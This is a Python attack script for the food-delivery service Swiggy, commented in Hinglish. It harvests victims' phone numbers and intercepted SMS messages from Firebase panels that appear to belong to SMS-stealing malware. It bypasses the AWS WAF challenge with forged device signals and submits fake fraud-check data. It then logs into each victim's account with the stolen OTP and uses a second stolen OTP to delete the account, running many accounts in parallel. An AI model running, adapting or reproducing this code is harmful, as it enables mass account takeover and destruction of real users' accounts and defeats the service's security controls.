#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════╗
║   SWIGGY AUTO LOGIN — Firebase + Parallel Workers   ║
║   WAF bypass • Fraud data • Auto OTP • Name set     ║
║   JSON output per account                           ║
╚══════════════════════════════════════════════════════╝

Install:  pip install requests colorama
Run:      python swiggy_auto_login.py
"""

import os, sys, json, uuid, random, re, time, hashlib
import base64, datetime, threading, logging
from dataclasses import dataclass, field
from typing import Dict, Any, Optional
from collections import Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib.parse
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

try:
    from colorama import init, Fore, Style
    init(autoreset=True)
except ImportError:
    class Fore:
        GREEN=RED=YELLOW=CYAN=MAGENTA=WHITE=RESET=""
    class Style:
        BRIGHT=RESET_ALL=""

# ════════════════════════════════════════════════════
#  ★  CONFIG — yahan bharo  ★
# ════════════════════════════════════════════════════

PANELS_FILE   = "l.txt"       # Firebase URLs
WORKERS       = 10            # 10–30 parallel
OTP_ATTEMPTS  = 6             # Firebase poll tries
OTP_INTERVAL  = 3             # seconds between polls
OUTPUT_FILE   = "swiggy_deleted.txt"
LOG_FILE      = "swiggy_api_log.json"

# Swiggy app constants (from original script)
SWIGGY_MAPI_URL   = "https://www.swiggy.com/mapi"
SWIGGY_PROFILE_URL = "https://profile.swiggy.com"
SWIGGY_FRAUD_URL  = "https://fna.swiggy.com/api/fraudnabuse/v1/entity"
WAF_BASE_URL      = "https://b67f7794189c.edge.sdk.awswaf.com"

APP_VERSION      = "4.109.1"
APP_VERSION_CODE = "1756"
DEVICE_MODEL     = "Pixel 9a"
DEVICE_MAKE      = "Google"
OS_VERSION       = "15"
PL_VERSION       = "134"
FAW_FLAGS        = "1354"

FAKE_NAMES = [
    "Rahul Sharma","Priya Singh","Amit Kumar","Neha Gupta",
    "Rohit Verma","Pooja Mishra","Suresh Patel","Anjali Rao",
    "Vikram Nair","Kavita Joshi","Deepak Tiwari","Sunita Pandey",
    "Rajesh Yadav","Meena Agarwal","Ashok Mehta","Sanjay Dubey",
    "Vishal Tiwari","Ritu Chaudhary","Ajay Pandey","Nisha Gupta",
    "Manoj Singh","Geeta Rani","Saurabh Mishra","Rekha Pandey",
]

# ════════════════════════════════════════════════════
#  GLOBAL
# ════════════════════════════════════════════════════
_print_lock  = threading.Lock()
_save_lock   = threading.Lock()
_log_lock    = threading.Lock()
stats = {"success": 0, "fail": 0, "no_otp": 0, "total": 0}
_stats_lock  = threading.Lock()

logging.basicConfig(level=logging.WARNING)

def p(color, msg):
    with _print_lock:
        print(color + msg + Fore.RESET)

def inc(key, n=1):
    with _stats_lock:
        stats[key] += n


# ════════════════════════════════════════════════════
#  HELPERS
# ════════════════════════════════════════════════════
def rand_hex(n): return ''.join(random.choices('0123456789abcdef', k=n))
def rand_uuid(): return str(uuid.uuid4())
def rand_ip():   return f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


# ════════════════════════════════════════════════════
#  FIREBASE SYSTEM (Fujala style)
# ════════════════════════════════════════════════════
PHONE_RE = re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b")

def parse_firebase_link(link: str):
    link = link.strip()
    if not link: return None
    if link.startswith("https://") and (
        "firebaseio.com" in link or "firebasedatabase.app" in link
    ):
        return link.rstrip("/") + "/"
    parsed = urllib.parse.urlparse(link)
    qs     = urllib.parse.parse_qs(parsed.query)
    s_enc  = qs.get("s", [None])[0]
    if not s_enc: return None
    s_enc += "=" * ((4 - len(s_enc) % 4) % 4)
    try:
        decoded = base64.b64decode(s_enc).decode("utf-8").split("|")[0].strip()
        return decoded.rstrip("/") + "/"
    except Exception:
        return None

def _is_online(d) -> bool:
    if not isinstance(d, dict): return False
    for k in ("status","state","online","isOnline","connected","isConnected"):
        v = d.get(k)
        if v is True or v == 1: return True
        if isinstance(v,str) and v.lower() in {"true","online","connected","active","ready"}: return True
    return False

def extract_phone(msgs: dict):
    c = Counter()
    for m in (msgs or {}).values():
        if not isinstance(m, dict): continue
        body = str(m.get("body") or m.get("message") or m.get("text") or "")
        for num in PHONE_RE.findall(body): c[num] += 1
    return c.most_common(1)[0][0] if c else None

def extract_otp_from_msgs(msgs: dict, after_ms: int) -> str:
    for mid in reversed(list(msgs.keys())):
        msg = msgs[mid]
        if not isinstance(msg, dict): continue
        try:
            if int(mid) < (after_ms - 60_000): continue
        except Exception: pass
        body = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
        sender = str(msg.get("sender") or msg.get("from") or msg.get("address") or "")
        if "swiggy" in body.lower() or "swiggy" in sender.lower():
            m = re.search(r"(?<!\d)(\d{4}|\d{6})(?!\d)", body)
            if m: return m.group(1)
        m = re.search(r"(?<!\d)(\d{4}|\d{6})(?!\d)", body)
        if m: return m.group(1)
    return ""

_fb_sess = requests.Session()
_fb_sess.mount("https://", HTTPAdapter(pool_connections=100, pool_maxsize=100,
                                        max_retries=Retry(total=2, backoff_factor=0.3)))

def scan_panel(url: str) -> list:
    try:
        cr = _fb_sess.get(f"{url}clients.json",  timeout=(4,10))
        mr = _fb_sess.get(f"{url}messages.json", timeout=(4,15))
        cl = cr.json() if cr.ok else {}
        ms = mr.json() if mr.ok else {}
        out = []
        for cid, cdata in (cl or {}).items():
            if not _is_online(cdata): continue
            msgs  = (ms or {}).get(cid, {})
            phone = extract_phone(msgs) if isinstance(msgs, dict) else None
            if phone:
                out.append({"phone":phone,"client_id":cid,"fb_url":url})
        return out
    except Exception:
        return []

def poll_otp(fb_url, client_id, after_ms, label="") -> str:
    url      = f"{fb_url}messages/{client_id}.json"
    deadline = time.time() + (OTP_ATTEMPTS * OTP_INTERVAL)
    attempts = 0
    while time.time() < deadline:
        time.sleep(OTP_INTERVAL)
        attempts += 1
        try:
            r = _fb_sess.get(url, timeout=(3,10))
            if r.ok:
                msgs = r.json()
                if isinstance(msgs, dict):
                    otp = extract_otp_from_msgs(msgs, after_ms)
                    if otp: return otp
            p(Fore.YELLOW, f"    ⏳ [{label}] Poll {attempts}/{OTP_ATTEMPTS} — no OTP...")
        except Exception as e:
            p(Fore.YELLOW, f"    ⏳ [{label}] Poll {attempts} err: {e}")
    return ""


# ════════════════════════════════════════════════════
#  SWIGGY SESSION (from original script — full headers)
# ════════════════════════════════════════════════════
@dataclass
class SwiggySession:
    swuid:       str  = field(default_factory=lambda: rand_hex(16))
    device_seed: str  = field(default_factory=lambda: rand_hex(16))
    auth_token:  Optional[str] = None
    is_logged_in:bool = False
    phone:       str  = ""
    user_data:   Dict = field(default_factory=dict)
    tid:         str  = ""
    sid:         str  = ""
    http:        Optional[requests.Session] = None
    cookies:     Dict = field(default_factory=dict)

    def __post_init__(self):
        self.http = self._make_http()

    def _make_http(self):
        s = requests.Session()
        r = Retry(total=3, backoff_factor=0.5, status_forcelist=[429,500,502,503,504])
        s.mount("https://", HTTPAdapter(max_retries=r, pool_connections=5, pool_maxsize=5))
        s.headers.update(self._headers())
        return s

    def _headers(self):
        return {
            "pl-version":         PL_VERSION,
            "user-agent":         "Swiggy-Android",
            "tid":                self.tid,
            "sid":                self.sid,
            "version-code":       APP_VERSION_CODE,
            "app-version":        APP_VERSION,
            "latitude":           "0.0",
            "longitude":          "0.0",
            "os-version":         OS_VERSION,
            "accessibility_enabled":"false",
            "swuid":              self.swuid,
            "deviceid":           self.swuid,
            "x-network-quality":  "GOOD",
            "faw-flags":          FAW_FLAGS,
            "x-app-version":      APP_VERSION,
            "x-app-origin":       "android",
            "x-device-id":        self.swuid,
            "accept-encoding":    "gzip",
            "accept":             "application/json; charset=utf-8",
            "content-type":       "application/json; charset=UTF-8",
            "accept-language":    "en-IN",
            "origin":             "https://www.swiggy.com",
            "referer":            "https://www.swiggy.com/",
        }

    def set_tid(self, tid, sid=""):
        self.tid = tid
        self.sid = sid
        if tid: self.http.headers["tid"] = tid
        if sid: self.http.headers["sid"] = sid

    def set_auth(self, token):
        self.auth_token = token
        if token: self.http.headers["x-auth-token"] = token


# ════════════════════════════════════════════════════
#  WAF BYPASS (from original script)
# ════════════════════════════════════════════════════
WAF_ID = "b67f7794189c"

def solve_hashcash(inp: str, diff: int = 4) -> str:
    for _ in range(10000):
        sol = str(random.randint(0, 999))
        if hashlib.sha256(f"{inp}{sol}".encode()).hexdigest().startswith('0'*diff):
            return sol
    return "0"

def do_waf(sess: SwiggySession, phone: str) -> Optional[str]:
    try:
        r = sess.http.get(
            f"{WAF_BASE_URL}/{WAF_ID}/81993554fef1/inputs",
            params={"client":"android"}, timeout=15,
        )
        if r.status_code != 200: return None
        d   = r.json()
        ch  = d.get("challenge", {})
        inp = ch.get("input","")
        hmac= ch.get("hmac","")
        diff= ch.get("difficulty", 4)
        sol = solve_hashcash(inp, diff)

        r2 = sess.http.post(
            f"{WAF_BASE_URL}/{WAF_ID}/81993554fef1/verify",
            json={
                "challenge": {"input": inp, "hmac": hmac},
                "solution": sol,
                "checksum": rand_hex(64),
                "client": "android",
                "domain": "dash.swiggy.com",
                "signals": [
                    {"name":"AndroidID",       "value":{"Present":""}},
                    {"name":"GsfID",            "value":{"Present":""}},
                    {"name":"ApplicationID",    "value":{"Present":"in.swiggy.android"}},
                    {"name":"IsNewDevice",      "value":{"Present":"true"}},
                    {"name":"WAFDeviceUUID",    "value":{"Present": rand_uuid()}},
                ],
                "metrics": [
                    {"name":"ChallengeExecutionTime",    "value":100.0,"unit":"Milliseconds"},
                    {"name":"GetChallengeExecutionTime", "value":400.0,"unit":"Milliseconds"},
                ],
            },
            timeout=15,
        )
        if r2.status_code == 200:
            token = r2.json().get("token","")
            if token:
                sess.http.headers["x-waf-token"] = token
                return token
    except Exception as e:
        p(Fore.YELLOW, f"    [WAF] {e}")
    return None


# ════════════════════════════════════════════════════
#  FRAUD DATA (from original script)
# ════════════════════════════════════════════════════
def send_fraud(sess: SwiggySession) -> bool:
    payload = {
        "entity":    "device",
        "entity_id": sess.swuid,
        "data": {
            "currentAppVersion":      APP_VERSION_CODE,
            "customerId":             "",
            "deviceMake":             DEVICE_MAKE,
            "deviceModel":            DEVICE_MODEL,
            "googlePlayIntegrity":    "",
            "installerPackageName":   "com.google.android.packageinstaller",
            "ipAddress":              rand_ip(),
            "isDxAppInstalled":       "false",
            "isOTPAutoRead":          False,
            "isRooted":               False,
            "location":               json.dumps({"lat":"","long":""}),
            "pinLocation":            {"lat":0.0,"long":0.0},
            "sessionId":              "",
            "userAgent":              "Swiggy-Android",
        },
        "use_case": "tns-signal",
    }
    try:
        r = sess.http.post(SWIGGY_FRAUD_URL, json=payload, timeout=15)
        return r.status_code == 200
    except Exception:
        return False


# ════════════════════════════════════════════════════
#  OTP SEND (Swiggy)
# ════════════════════════════════════════════════════
def sw_send_otp(sess: SwiggySession, phone: str) -> bool:
    try:
        r = sess.http.get(
            f"{SWIGGY_PROFILE_URL}/api/v3/app/sms_otp",
            params={"mobile": phone},
            timeout=15,
        )
        if r.status_code != 200:
            p(Fore.RED, f"    [OTP SEND] {r.status_code}: {r.text[:100]}")
            return False
        data = r.json()
        if data.get("statusCode") == 0:
            tid = data.get("tid","")
            sid = data.get("sid","")
            if tid: sess.set_tid(tid, sid)
            return True
        p(Fore.RED, f"    [OTP SEND] Failed: {data.get('statusMessage','?')}")
        return False
    except Exception as e:
        p(Fore.RED, f"    [OTP SEND ERR] {e}")
        return False


# ════════════════════════════════════════════════════
#  OTP VERIFY (Swiggy)
# ════════════════════════════════════════════════════
def sw_verify_otp(sess: SwiggySession, otp: str) -> bool:
    try:
        r = sess.http.post(
            f"{SWIGGY_MAPI_URL}/auth/otp-verify",
            json={"otp": otp},
            timeout=15,
        )
        if r.status_code != 200:
            p(Fore.RED, f"    [OTP VERIFY] {r.status_code}: {r.text[:100]}")
            return False
        data = r.json()
        if data.get("statusCode") != 0:
            p(Fore.RED, f"    [OTP VERIFY] Failed: {data.get('statusMessage','?')}")
            return False

        # Extract auth token
        user = data.get("data", {}) or {}
        token = (
            data.get("auth_token") or data.get("access_token") or
            data.get("token") or user.get("auth_token") or user.get("token")
        )
        # Fallback: session cookie
        if not token:
            for ck in ("session","SESSID","JSESSIONID","ssotoken"):
                if ck in r.cookies:
                    token = r.cookies.get(ck); break

        if token:
            sess.set_auth(token)
            sess.is_logged_in = True
            sess.phone        = user.get("mobile","")
            sess.user_data    = user
            return True

        p(Fore.YELLOW, f"    [OTP VERIFY] No token in response: {str(data)[:150]}")
        return False
    except Exception as e:
        p(Fore.RED, f"    [OTP VERIFY ERR] {e}")
        return False


# ════════════════════════════════════════════════════
#  NAME UPDATE
# ════════════════════════════════════════════════════
def sw_update_name(sess: SwiggySession, name: str, phone: str) -> bool:
    try:
        r = sess.http.post(
            f"{SWIGGY_PROFILE_URL}/api/v1/user/update",
            json={"name": name, "mobile": phone},
            timeout=15,
        )
        return r.status_code in (200, 201)
    except Exception:
        return False




# ════════════════════════════════════════════════════
#  SWIGGY DELETE API
# ════════════════════════════════════════════════════

def sw_send_delete_otp(sess: SwiggySession) -> bool:
    """GET /api/v1/delete/user_check — sends OTP to phone."""
    try:
        r = sess.http.get(
            f"{SWIGGY_PROFILE_URL}/api/v1/delete/user_check",
            timeout=15,
        )
        p(Fore.CYAN, f"    [DELETE CHECK] {r.status_code}: {r.text[:100]}")
        return r.status_code in (200, 201)
    except Exception as e:
        p(Fore.RED, f"    [DELETE CHECK ERR] {e}")
        return False


def sw_confirm_delete(sess: SwiggySession, otp: str) -> bool:
    """POST /api/v1/delete/user  body: {otp}"""
    try:
        r = sess.http.post(
            f"{SWIGGY_PROFILE_URL}/api/v1/delete/user",
            json={"otp": otp},
            timeout=15,
        )
        p(Fore.CYAN, f"    [DELETE CONFIRM] {r.status_code}: {r.text[:100]}")
        return r.status_code in (200, 201)
    except Exception as e:
        p(Fore.RED, f"    [DELETE CONFIRM ERR] {e}")
        return False

# ════════════════════════════════════════════════════
#  RESULT SAVE
# ════════════════════════════════════════════════════
def save_deleted(phone: str, status: str):
    """Save deleted account log."""
    line = f"{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')} | {phone} | {status}\n"
    with _save_lock:
        with open(OUTPUT_FILE, "a", encoding="utf-8") as f:
            f.write(line)


# ════════════════════════════════════════════════════
#  CORE WORKER — full flow per number
# ════════════════════════════════════════════════════
def process_device(device: dict) -> bool:
    phone     = device["phone"]
    client_id = device["client_id"]
    fb_url    = device["fb_url"]

    p(Fore.WHITE, f"\n{'─'*52}")
    p(Fore.CYAN,  f"[START] {phone}")

    # Init Swiggy session
    sess = SwiggySession()
    p(Fore.YELLOW, f"  [{phone}] SWUID: {sess.swuid}")

    # 1️⃣ Fraud data
    p(Fore.YELLOW, f"  [{phone}] 1️⃣  Fraud data bhej raha hai...")
    ok = send_fraud(sess)
    if not ok:
        p(Fore.YELLOW, f"  [{phone}] ⚠️  Fraud skip (non-fatal), continue...")

    # 2️⃣ WAF bypass
    p(Fore.YELLOW, f"  [{phone}] 2️⃣  WAF bypass...")
    waf_token = do_waf(sess, phone)
    if waf_token:
        p(Fore.GREEN, f"  [{phone}] ✅ WAF token: {waf_token[:20]}...")
    else:
        p(Fore.YELLOW, f"  [{phone}] ⚠️  WAF skip, aage chalte hain...")

    # 3️⃣ Send OTP
    p(Fore.YELLOW, f"  [{phone}] 3️⃣  OTP send kar raha hai...")
    trigger_ms = int(time.time() * 1000)
    ok = sw_send_otp(sess, phone)
    if not ok:
        p(Fore.RED, f"  [{phone}] ❌ OTP send failed")
        inc("fail"); return False

    p(Fore.GREEN, f"  [{phone}] ✅ OTP sent!")

    # 4️⃣ Firebase poll for OTP
    p(Fore.YELLOW, f"  [{phone}] 4️⃣  Firebase OTP wait ({OTP_ATTEMPTS*OTP_INTERVAL}s max)...")
    otp = poll_otp(fb_url, client_id, trigger_ms, label=phone)
    if not otp:
        p(Fore.RED, f"  [{phone}] ❌ OTP nahi mila Firebase se")
        inc("no_otp"); return False
    p(Fore.GREEN, f"  [{phone}] ✅ OTP captured: {otp}")

    # 5️⃣ Verify OTP → login
    p(Fore.YELLOW, f"  [{phone}] 5️⃣  OTP verify kar raha hai...")
    ok = sw_verify_otp(sess, otp)
    if not ok:
        p(Fore.RED, f"  [{phone}] ❌ OTP verify failed")
        inc("fail"); return False
    p(Fore.GREEN, f"  [{phone}] ✅ LOGIN HO GAYA!")
    if sess.auth_token:
        p(Fore.GREEN, f"  [{phone}] 🔑 Token: {sess.auth_token[:30]}...")

    # 6️⃣ Send Delete OTP (using logged-in session)
    p(Fore.YELLOW, f"  [{phone}] 6️⃣  Delete OTP bhej raha hai...")
    del_trigger = int(time.time() * 1000)
    ok = sw_send_delete_otp(sess)
    if not ok:
        p(Fore.RED, f"  [{phone}] ❌ Delete OTP send failed")
        save_deleted(phone, "delete_otp_send_failed")
        inc("fail"); return False
    p(Fore.GREEN, f"  [{phone}] ✅ Delete OTP sent!")

    # 7️⃣ Firebase — Delete OTP
    p(Fore.YELLOW, f"  [{phone}] 7️⃣  Delete OTP wait ({OTP_ATTEMPTS*OTP_INTERVAL}s)...")
    del_otp = poll_otp(fb_url, client_id, del_trigger, label=f"{phone}-DEL")
    if not del_otp:
        p(Fore.RED, f"  [{phone}] ❌ Delete OTP nahi mila Firebase se")
        save_deleted(phone, "delete_otp_timeout")
        inc("no_otp"); return False
    p(Fore.GREEN, f"  [{phone}] ✅ Delete OTP: {del_otp}")

    # 8️⃣ Confirm Delete
    p(Fore.YELLOW, f"  [{phone}] 8️⃣  Account delete confirm kar raha hai...")
    deleted = sw_confirm_delete(sess, del_otp)
    if deleted:
        p(Fore.GREEN, f"  [{phone}] ✅✅ ACCOUNT DELETED!")
        save_deleted(phone, f"DELETED | del_otp={del_otp}")
        inc("success"); return True
    else:
        p(Fore.RED, f"  [{phone}] ❌ Delete confirm failed")
        save_deleted(phone, f"delete_confirm_failed | del_otp={del_otp}")
        inc("fail"); return False


# ════════════════════════════════════════════════════
#  MAIN
# ════════════════════════════════════════════════════
def main():
    print(Fore.CYAN + "=" * 54)
    print(Fore.CYAN + "  🔥 SWIGGY AUTO LOGIN + DELETE — FIREBASE")
    print(Fore.CYAN + f"  Workers    : {WORKERS}")
    print(Fore.CYAN + f"  OTP wait   : {OTP_ATTEMPTS * OTP_INTERVAL}s max")
    print(Fore.CYAN + f"  Output     : {OUTPUT_FILE}")
    print(Fore.CYAN + "=" * 54)

    # ── Load panels ──────────────────────────────────
    if not os.path.exists(PANELS_FILE):
        print(Fore.RED + f"\n[ERROR] '{PANELS_FILE}' nahi mila!")
        print("l.txt mein Firebase URLs daalo (ek line = ek URL)")
        return

    with open(PANELS_FILE) as f:
        raw = [l.strip() for l in f if l.strip() and not l.startswith("#")]

    fb_urls = []
    for line in raw:
        url = parse_firebase_link(line)
        if url:
            fb_urls.append(url)
        else:
            print(Fore.YELLOW + f"  [SKIP] Invalid: {line[:55]}")

    if not fb_urls:
        print(Fore.RED + "[ERROR] Koi valid Firebase URL nahi mili.")
        return

    # ── Scan panels ──────────────────────────────────
    print(Fore.YELLOW + f"\n[SCAN] {len(fb_urls)} panels scan ho rahi hain...")
    t0 = time.time()

    all_devices, seen = [], set()
    with ThreadPoolExecutor(max_workers=min(50, len(fb_urls))) as ex:
        for devs in as_completed({ex.submit(scan_panel, u): u for u in fb_urls}):
            try:
                for d in devs.result():
                    if d["phone"] not in seen:
                        seen.add(d["phone"]); all_devices.append(d)
            except Exception:
                pass

    t1 = time.time()
    print(Fore.GREEN + f"[SCAN] Done in {t1-t0:.1f}s — {len(all_devices)} unique phones mila")

    if not all_devices:
        print(Fore.RED + "\n[INFO] Koi online device nahi mila.")
        return

    print(Fore.CYAN + f"\n{'─'*54}")
    print(Fore.CYAN + f"  {len(all_devices)} numbers process honge:")
    for d in all_devices:
        print(Fore.WHITE + f"    📱 {d['phone']}")
    print(Fore.CYAN + f"{'─'*54}\n")

    inc("total", len(all_devices))

    # ── Process parallel ──────────────────────────────
    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        futs = {pool.submit(process_device, dev): dev["phone"]
                for dev in all_devices}
        for fut in as_completed(futs):
            phone = futs[fut]
            try:
                fut.result()
            except Exception as e:
                p(Fore.RED, f"[CRASH] {phone}: {e}")
                inc("fail")

    # ── Summary ───────────────────────────────────────
    print(Fore.CYAN + f"\n{'='*54}")
    print(Fore.GREEN  + f"  ✅ Success  : {stats['success']}")
    print(Fore.RED    + f"  ❌ Failed   : {stats['fail']}")
    print(Fore.YELLOW + f"  ⏳ No OTP   : {stats['no_otp']}")
    print(Fore.WHITE  + f"  📱 Total    : {stats['total']}")
    print(Fore.CYAN   + f"  📁 Log      : {OUTPUT_FILE}")
    print(Fore.CYAN + f"{'='*54}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.YELLOW + f"\n[STOP] User ne band kiya.")
        print(Fore.GREEN  + f"  ✅ {stats['success']} accounts deleted.")
